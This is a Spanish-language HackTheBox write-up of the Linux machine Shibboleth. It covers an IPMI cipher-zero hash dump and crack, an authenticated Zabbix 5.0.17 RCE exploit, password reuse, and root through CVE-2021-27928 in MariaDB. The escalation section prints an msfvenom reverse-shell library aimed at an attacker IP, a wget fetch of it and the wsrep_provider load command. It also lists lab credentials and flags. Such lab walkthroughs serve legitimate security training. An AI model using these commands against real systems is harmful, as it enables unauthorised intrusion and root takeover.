+++
draft = false
date = 2026-12-26T20:00:00Z
title = "Shibboleth Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Medium"
description = "Writeup de Shibboleth (HTB, Medium): volcado y crackeo de hash IPMI (cipher zero), RCE autenticado en Zabbix 5.0.17, movimiento lateral por reuso de contraseña y escalada a root explotando CVE-2021-27928 en MariaDB (wsrep_provider)."
slug = "shibboleth"
authors = []
tags = ["IPMI", "Zabbix", "MariaDB", "CVE-2021-27928", "PasswordReuse", "RCE"]
categories = []
externalLink = ""
series = ["HackTheBox Writeups"]
+++

# Introducción

Shibboleth es una máquina Linux de dificultad media cuyo punto de entrada aprovecha una debilidad conocida del protocolo IPMI (cipher zero) para filtrar el hash de un usuario administrador. Tras crackearlo offline, la contraseña obtenida resulta válida en una instancia de Zabbix expuesta en un subdominio, lo que permite explotar una vulnerabilidad de ejecución remota de código autenticada sobre la versión 5.0.17. Desde ahí se logra acceso como el usuario `zabbix`, y la reutilización de la misma contraseña permite movernos lateralmente hacia la cuenta local `ipmi-svc`. La escalada final a `root` se consigue extrayendo credenciales de la configuración de Zabbix y explotando la CVE-2021-27928 en MariaDB, que permite cargar una librería arbitraria como plugin y obtener ejecución de código con los privilegios del proceso de base de datos.

# Enumeración Nmap

Se realiza un escaneo de puertos abiertos:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.105.162 -oG allPorts
```

El resultado del escaneo revela únicamente el puerto 80/TCP abierto, por lo que realizamos un escaneo de servicio y versiones sobre este puerto:

```bash
sudo nmap -p80 -sCV 10.129.105.162 -oN portServices
```

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 18:41 -0500
Stats: 0:00:06 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 0.00% done
Nmap scan report for 10.129.105.162
Host is up (0.15s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Did not follow redirect to http://shibboleth.htb/
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: Host: shibboleth.htb

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.63 seconds
```

Del resultado obtenemos el servicio que corre detrás del puerto; además encontramos el nombre de dominio `shibboleth.htb`, por lo que lo agregamos a nuestro `/etc/hosts`:

```bash
cat /etc/hosts | tail -n 1
10.129.105.162  shibboleth.htb
```

Ahora realizamos una búsqueda de subdominios con el siguiente comando:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://shibboleth.htb/ -H "Host: FUZZ.shibboleth.htb" -fw 18

________________________________________________

 :: Method           : GET
 :: URL              : http://shibboleth.htb/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.shibboleth.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 18
________________________________________________

zabbix                  [Status: 200, Size: 3686, Words: 192, Lines: 30, Duration: 159ms]
monitor                 [Status: 200, Size: 3686, Words: 192, Lines: 30, Duration: 156ms]
monitoring              [Status: 200, Size: 3686, Words: 192, Lines: 30, Duration: 160ms]
```

Encontramos los subdominios `zabbix`, `monitor` y `monitoring`, por lo que los agregamos a nuestro `/etc/hosts`.

Antes de continuar con la enumeración HTTP, realizamos un escaneo de Nmap para revisar los puertos UDP:

```bash
nmap -sU --top-ports 100 --max-retries 2 -T4 10.129.105.162 -oN udpPorts

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 18:53 -0500
Warning: 10.129.105.162 giving up on port because retransmission cap hit (2).
Nmap scan report for shibboleth.htb (10.129.105.162)
Host is up (0.15s latency).
Not shown: 84 open|filtered udp ports (no-response)
PORT      STATE  SERVICE
88/udp    closed kerberos-sec
111/udp   closed rpcbind
138/udp   closed netbios-dgm
158/udp   closed pcmail-srv
443/udp   closed https
623/udp   open   asf-rmcp
1030/udp  closed iad1
1434/udp  closed ms-sql-m
1645/udp  closed radius
2048/udp  closed dls-monitor
3283/udp  closed netassistant
4500/udp  closed nat-t-ike
32768/udp closed omad
49153/udp closed unknown
49186/udp closed unknown
49188/udp closed unknown

Nmap done: 1 IP address (1 host up) scanned in 10.72 seconds
```

# Explotando IPMI

Encontramos el puerto 623/UDP abierto, correspondiente al servicio IPMI (Intelligent Platform Management Interface).

IPMI es un estándar que permite administrar y monitorear servidores de forma remota, independientemente del sistema operativo o de si están encendidos. Permite realizar tareas como encender, apagar y reiniciar equipos, gestionar su arranque, recuperarlos ante fallos y supervisar componentes de hardware como temperaturas, voltajes y ventiladores.

Para más información sobre cómo explotar este servicio, se puede consultar el siguiente enlace de HackTricks: https://hacktricks.wiki/es/network-services-pentesting/623-udp-ipmi.html#descripci%C3%B3n-general-de-ipmi

Podemos identificar la versión de IPMI con el siguiente comando de Nmap:

```bash
nmap -sU --script ipmi-version -p 623 10.129.105.162
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-26 18:56 -0500
Nmap scan report for shibboleth.htb (10.129.105.162)
Host is up (0.15s latency).

PORT    STATE SERVICE
623/udp open  asf-rmcp
| ipmi-version: 
|   Version: 
|     IPMI-2.0
|   UserAuth: password, md5, md2, null
|   PassAuth: auth_msg, auth_user, non_null_user
|_  Level: 1.5, 2.0

Nmap done: 1 IP address (1 host up) scanned in 0.64 seconds
```

Este servicio tiene una vulnerabilidad conocida como "cipher zero", que permite obtener el hash de un usuario sin autenticación previa. Para comprobar si el servicio es vulnerable, podemos usar el siguiente módulo de Metasploit:

```bash
msfconsole
use auxiliary/scanner/ipmi/ipmi_cipher_zero
set RHOSTS 10.129.105.162
run

[*] Sending IPMI requests to 10.129.105.162->10.129.105.162 (1 hosts)
[+] 10.129.105.162:623 - IPMI - VULNERABLE: Accepted a session open request for cipher zero
```

Confirmamos que el servicio es vulnerable. Para explotarlo utilizamos el siguiente módulo:

```bash
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS 10.129.105.162
run

[+] 10.129.105.162:623 - IPMI - Hash found: Administrator:ef40f6e60202000037060d0e8ac6576cc449c70a38b211f83fb4815b868ec98563bc4f8c558b7fc7a123456789abcdefa123456789abcdef140d41646d696e6973747261746f72:c8add6e75a8b75d5e2d6423867739dae81d5fd6e
```

Obtenemos el hash del usuario `Administrator`, lo guardamos en un archivo llamado `hash.txt` y lo crackeamos con `hashcat`:

```bash
cat hash.txt  
ef40f6e60202000037060d0e8ac6576cc449c70a38b211f83fb4815b868ec98563bc4f8c558b7fc7a123456789abcdefa123456789abcdef140d41646d696e6973747261746f72:c8add6e75a8b75d5e2d6423867739dae81d5fd6e

hashcat -m 7300 hash.txt /usr/share/wordlists/rockyou.txt

Watchdog: Hardware monitoring interface not found on your system.
Watchdog: Temperature abort trigger disabled.

Host memory allocated for this attack: 514 MB (10467 MB free)

ef40f6e60202000037060d0e8ac6576cc449c70a38b211f83fb4815b868ec98563bc4f8c558b7fc7a123456789abcdefa123456789abcdef140d41646d696e6973747261746f72:c8add6e75a8b75d5e2d6423867739dae81d5fd6e:ilovepumkinpie1
```

Encontramos que la contraseña de `Administrator` es `ilovepumkinpie1`.

# Enumeración HTTP

Al entrar al dominio principal, nos encontramos con la siguiente página, que no presenta ninguna funcionalidad relevante para investigar:

<img alt="Captura de Shibboleth Machine: Enumeración HTTP" width="1723" height="860" decoding="async" src="/images/Pasted image 20261226221239.png">

Inspeccionando el subdominio `zabbix.shibboleth.htb`, encontramos que está corriendo Zabbix, una plataforma de monitorización distribuida y de código abierto, pensada para vigilar en tiempo real el estado y rendimiento de redes, servidores, máquinas virtuales, bases de datos, aplicaciones y servicios en la nube.

Nos encontramos con un formulario de login, por lo que probamos las credenciales obtenidas mediante la explotación de IPMI:

<img alt="Captura de Shibboleth Machine: Enumeración HTTP" width="1162" height="646" loading="lazy" decoding="async" src="/images/Pasted image 20261226221505.png">

Las credenciales son válidas, por lo que accedemos al dashboard, donde identificamos la versión `Zabbix 5.0.17`. Al realizar una búsqueda con `searchsploit`, encontramos el siguiente exploit:

```bash
searchsploit zabbix 5.0.17
---------------------------------------------------------
Zabbix 5.0.17 - Authenticated Remote Code Execution (RCE)
---------------------------------------------------------
php/webapps/50816.py
---------------------------------------------------------
```

Descargamos el exploit con el siguiente comando:

```bash
searchsploit -m php/webapps/50816.py
```

Nos ponemos en escucha por el puerto 2222 con `penelope`, y posteriormente ejecutamos el script de la siguiente forma:

```bash
python3 50816.py http://zabbix.shibboleth.htb Administrator ilovepumkinpie1 10.10.14.187 2222

[*] this exploit is tested against Zabbix 5.0.17 only
[*] can reach the author @ https://hussienmisbah.github.io/
[+] the payload has been Uploaded Successfully
[+] you should find it at http://zabbix.shibboleth.htb/items.php?form=update&hostid=10084&itemid=33617
[+] set the listener at 2222 please...
```

Obtenemos una consola interactiva como el usuario `zabbix`:

```bash
zabbix@shibboleth:/$ id
uid=110(zabbix) gid=118(zabbix) groups=118(zabbix)
```

# Movimiento lateral

Comenzamos enumerando los usuarios del sistema con el siguiente comando:

```bash
zabbix@shibboleth:/$ cat /etc/passwd | grep "sh"

root:x:0:0:root:/root:/bin/bash
ipmi-svc:x:1000:1000:ipmi-svc,,,:/home/ipmi-svc:/bin/bash
```

Encontramos al usuario `ipmi-svc`, que parece ser una cuenta de servicio asociada a IPMI, por lo que probamos si la contraseña encontrada anteriormente se reutiliza:

```bash
zabbix@shibboleth:/$ su ipmi-svc
Password:ilovepumkinpie1
ipmi-svc@shibboleth:/$
```

Ahora podemos leer `user.txt`:

```bash
ipmi-svc@shibboleth:/tmp$ cd /home/ipmi-svc/
ipmi-svc@shibboleth:~$ cat user.txt 
dd76662b301ece16baef9cda7a6017ea
```

# Escalada de privilegios

Con el nuevo usuario, buscamos archivos sobre los que tengamos permiso de lectura:

```bash
ipmi-svc@shibboleth:/$ find / -group $(id -gn ipmi-svc) -type f -perm -g+r 2>/dev/null | grep -vE "proc|sys"

/home/ipmi-svc/.cache/motd.legal-displayed
/home/ipmi-svc/.vimrc
/home/ipmi-svc/.bash_logout
/home/ipmi-svc/.profile
/home/ipmi-svc/.bashrc
/home/ipmi-svc/user.txt
/etc/zabbix/zabbix_server.conf.dpkg-dist
/etc/zabbix/zabbix_server.conf
```

Al inspeccionar los archivos, encontramos datos de conexión a la base de datos en `zabbix_server.conf`:

```bash
cat /etc/zabbix/zabbix_server.conf | grep -iE "pass|user"

### Option: DBUser
#       Database user.
# DBUser=
DBUser=zabbix
### Option: DBPassword
#       Database password.
#       Comment this line if no password is used.
DBPassword=bloooarskybluh
#       Temporary file used for passing data from SNMP trap daemon to the server.
#       Number of pre-forked instances of pollers for passive proxies.
#       This parameter is used only for proxies in the passive mode.
#       This parameter is used only for proxies in the passive mode.
#       will try to switch to the user specified by the User configuration option instead.
#       Has no effect if started under a regular user.
### Option: User
#       Drop privileges to a specific, existing user on the system.
# User=zabbix
####### For advanced users - TLS ciphersuite selection criteria #######
```

Con las credenciales de la base de datos, nos autenticamos:

```bash
mysql -u zabbix -pbloooarskybluh
```

Confirmamos que se trata de una instancia MariaDB en su versión 10.3.25:

```bash
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 1012
Server version: 10.3.25-MariaDB-0ubuntu0.20.04.1 Ubuntu 20.04

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> SELECT VERSION();
+----------------------------------+
| VERSION()                        |
+----------------------------------+
| 10.3.25-MariaDB-0ubuntu0.20.04.1 |
+----------------------------------+
```

Investigando sobre MariaDB 10.3, encontramos la CVE-2021-27928, que permite ejecución remota de código siempre que el usuario de la base de datos cuente con permisos `GRANT`.

Al revisar los privilegios del usuario, obtenemos lo siguiente:

```bash
MariaDB [(none)]> SHOW GRANTS;
+---------------------------------------------------------------------------------------------------------------+
| Grants for zabbix@localhost                                                                                   |
+---------------------------------------------------------------------------------------------------------------+
| GRANT SUPER ON *.* TO `zabbix`@`localhost` IDENTIFIED BY PASSWORD '*3F74D65BA647534AC75FBE1048027AC98EC75C4C' |
| GRANT ALL PRIVILEGES ON `zabbix`.* TO `zabbix`@`localhost`                                                    |
+---------------------------------------------------------------------------------------------------------------+
2 rows in set (0.000 sec)
```

Confirmamos además que el proceso de la base de datos corre como `root`, lo que convierte la explotación de la CVE en una vía directa de escalada de privilegios:

```bash
ipmi-svc@shibboleth:/$ ps -eo user,pid,ppid,cmd | grep -E 'mariadbd|mysqld'

root        1265    1137 /usr/sbin/mysqld --basedir=/usr --datadir=/var/lib/mysql --plugin-dir=/usr/lib/x86_64-linux-gnu/mariadb19/plugin --user=root --skip-log-error --pid-file=/run/mysqld/mysqld.pid --socket=/var/run/mysqld/mysqld.sock
```

Para explotar la CVE, creamos una reverse shell con `msfvenom`:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.187 LPORT=3333 -f elf-so -o exploit.so
```

Transferimos el archivo a la máquina víctima:

```bash
wget 10.10.14.187/exploit.so
--2026-12-27 01:41:41--  http://10.10.14.187/exploit.so
Connecting to 10.10.14.187:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 476 [application/octet-stream]
Saving to: ‘exploit.so’

exploit.so
```

Nos ponemos en escucha en nuestra máquina atacante:

```bash
nc -nlvp 3333
```

Y desde la máquina víctima, ejecutamos el siguiente comando en la base de datos:

```bash
MariaDB [(none)]> SET GLOBAL wsrep_provider="/tmp/exploit.so";
ERROR 2013 (HY000): Lost connection to MySQL server during query
MariaDB [(none)]>
```

Con esto obtenemos una consola interactiva como `root`, lo que nos permite leer `root.txt`:

```bash
listening on [any] 3333 ...
connect to [10.10.14.187] from (UNKNOWN) [10.129.105.162] 57488
id
uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
45f3d71e26f17d5b35ae64c00cbb94e3
```

# Conclusiones

En Shibboleth, el punto de entrada no está en los servicios web habituales, sino en IPMI: su conocida vulnerabilidad de "cipher zero" permite filtrar el hash del usuario `Administrator` sin autenticación previa. Tras crackearlo con `hashcat`, la contraseña obtenida resulta ser la misma utilizada en una instancia de Zabbix expuesta en un subdominio, lo que habilita la explotación de un RCE autenticado conocido para la versión 5.0.17 y entrega una shell como el usuario `zabbix`.

El movimiento lateral se apoya nuevamente en la reutilización de contraseñas: la misma credencial de IPMI permite autenticarse como el usuario local `ipmi-svc`. Desde ahí, un archivo de configuración de Zabbix legible expone las credenciales de la base de datos MariaDB, cuya versión es vulnerable a la CVE-2021-27928. Al correr el proceso de base de datos como `root` y contar el usuario con privilegios `GRANT`, es posible cargar una librería maliciosa como plugin de replicación (`wsrep_provider`) y obtener ejecución de código arbitrario con privilegios de `root`.

En resumen, la máquina pone a prueba el conocimiento de vulnerabilidades específicas de IPMI, la disciplina de no reutilizar contraseñas entre distintos servicios, y la explotación de una CVE conocida en MariaDB a través de la carga de plugins.
